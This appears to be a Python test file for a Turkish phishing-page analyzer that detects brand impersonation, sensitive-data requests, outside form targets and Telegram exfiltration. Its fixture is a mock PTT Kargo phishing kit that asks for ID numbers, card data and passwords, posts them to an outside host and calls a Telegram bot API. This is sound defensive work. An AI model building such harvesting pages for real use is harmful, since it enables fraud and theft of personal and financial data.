import json

from analyzers import sayfa

PTT_KIT = """<html><head><title>PTT Kargo Takip</title>
<meta property="og:site_name" content="PTT">
<link rel="icon" href="/assets/ptt-favicon.ico"></head>
<body oncontextmenu="return false">
<img src="/img/ptt-logo.svg" alt="PTT">
<p>Gönderiniz adres eksikliği nedeniyle bekletilmektedir. Lütfen bilgilerinizi güncelleyin.</p>
<form action="https://baska-site.xyz/al.php">
  <label for="tc">T.C. Kimlik No</label><input id="tc" name="tc" maxlength="11">
  <input name="kartno" placeholder="Kart Numarası">
  <input name="cvv" placeholder="CVV">
  <input name="skt" placeholder="AA/YY">
  <input type="tel" name="gsm">
  <input type="password" name="sifre">
  <input type="hidden" name="token" value="x">
</form>
<script>fetch("https://api.telegram.org/bot123456:ABCDEFGHIJKLMNOPQRSTUVWXYZabcd/sendMessage")</script>
</body></html>"""


def kodlar(a):
    return [b.kod for b in a.bulgular]


def test_marka_formu_ve_bulgular():
    a = sayfa.analiz_et_html(PTT_KIT, "https://ptt-kargo.xyz/", "https://ptt-kargo.xyz/")
    assert a.sayfa_markasi == "ptt"
    yerler = {k.yer for k in a.marka_adaylari[0].kanitlar}
    assert {"baslik", "meta", "gorsel", "metin"} <= yerler
    assert {"tckn", "kart", "cvv", "son_kullanma", "telefon", "sifre"} <= set(a.istenen_veriler)
    assert a.has_login_form and a.alan_sayisi == 6          # gizli alan sayılmaz
    assert a.form_hedefleri == ["baska-site.xyz"]
    assert {"hassas_veri_talebi", "form_dis_hedef", "telegram_bot", "analiz_engeli"} <= set(kodlar(a))
    assert a.dil == "tr" and a.tema == "kargo"


def test_telegram_anahtari_raporda_maskelenir():
    a = sayfa.analiz_et_html(PTT_KIT)
    tg = next(b for b in a.bulgular if b.kod == "telegram_bot")
    assert "123456" in tg.aciklama and "ABCDEFGHIJ" not in tg.aciklama


def test_sosyal_paylasim_dugmeleri_marka_iddiasi_olusturmaz():
    html = """<html><head><title>Ucuz Araç Kiralama</title></head><body>
    <a href="https://wa.me/905551112233"><img src="/img/whatsapp-icon.png" alt="WhatsApp"></a>
    <a href="https://www.instagram.com/kiralama"><img src="/img/instagram.svg" alt="Instagram"></a>
    <p>WhatsApp ile rezervasyon. WhatsApp destek. WhatsApp hattı. WhatsApp'tan yazın. WhatsApp 7/24.</p>
    </body></html>"""
    assert sayfa.analiz_et_html(html).sayfa_markasi is None
    assert sayfa.analiz_et_html(html.replace("Ucuz Araç Kiralama", "WhatsApp Doğrulama")).sayfa_markasi == "whatsapp"


def test_metinde_az_gecen_marka_iddia_olusturmaz():
    html = "<html><head><title>Araç Kiralama</title></head><body><p>Araçlarımızda HGS var. HGS ücreti dahil. " \
           "HGS bakiyesi.</p>" + "<p>kiralama</p>" * 50 + "</body></html>"
    a = sayfa.analiz_et_html(html)
    assert a.sayfa_markasi is None and a.marka_adaylari[0].puan == 2.0


def test_resmi_siteden_kaynak_cekme():
    html = """<html><head><title>Haftanın Yıldızları - A101</title></head><body>
    <img src="https://cdn2.a101.com.tr/urun/1.jpg"></body></html>""" + "<p>x</p>" * 100
    a = sayfa.analiz_et_html(html, "https://a101-firsat.xyz/", "https://a101-firsat.xyz/")
    assert a.sayfa_markasi == "a101"
    assert "resmi_kaynak_kullanimi" in kodlar(a)


def test_arama_kutusu_veri_talebi_degil():
    html = """<html><head><title>Sorgu</title></head><body>
    <input type="text" name="q" placeholder="Modül ara (tc, gsm, iban...)">
    <input type="search" placeholder="TC sorgu"></body></html>""" + "<p>x</p>" * 100
    a = sayfa.analiz_et_html(html)
    assert a.istenen_veriler == [] and a.alan_sayisi == 0


def test_eposta_adresi_posta_adresi_degil():
    html = '<html><body><input name="email" placeholder="E-posta adresiniz"></body></html>' + "<p>x</p>" * 100
    assert sayfa.analiz_et_html(html).istenen_veriler == ["eposta"]


def test_icerik_durumu():
    assert sayfa.analiz_et_html("<html><body></body></html>").icerik_durumu == "bos"
    dolgu = "<p>x</p>" * 100
    assert sayfa.analiz_et_html(f"<html><head><title>Plesk Obsidian</title></head>{dolgu}</html>").icerik_durumu == "park"
    assert sayfa.analiz_et_html(f"<html><head><title>Just a moment...</title></head>{dolgu}</html>").icerik_durumu == "engel"


def test_klasorden_analiz(tmp_path):
    (tmp_path / "info.json").write_text(json.dumps({"hedef_url": "https://ptt-kargo.xyz/",
                                                    "son_url": "https://ptt-kargo.xyz/"}))
    (tmp_path / "html.txt").write_text(PTT_KIT, encoding="utf-8")
    a = sayfa.analiz_et(tmp_path)
    assert a.sayfa_markasi == "ptt" and a.hedef_url == "https://ptt-kargo.xyz/"
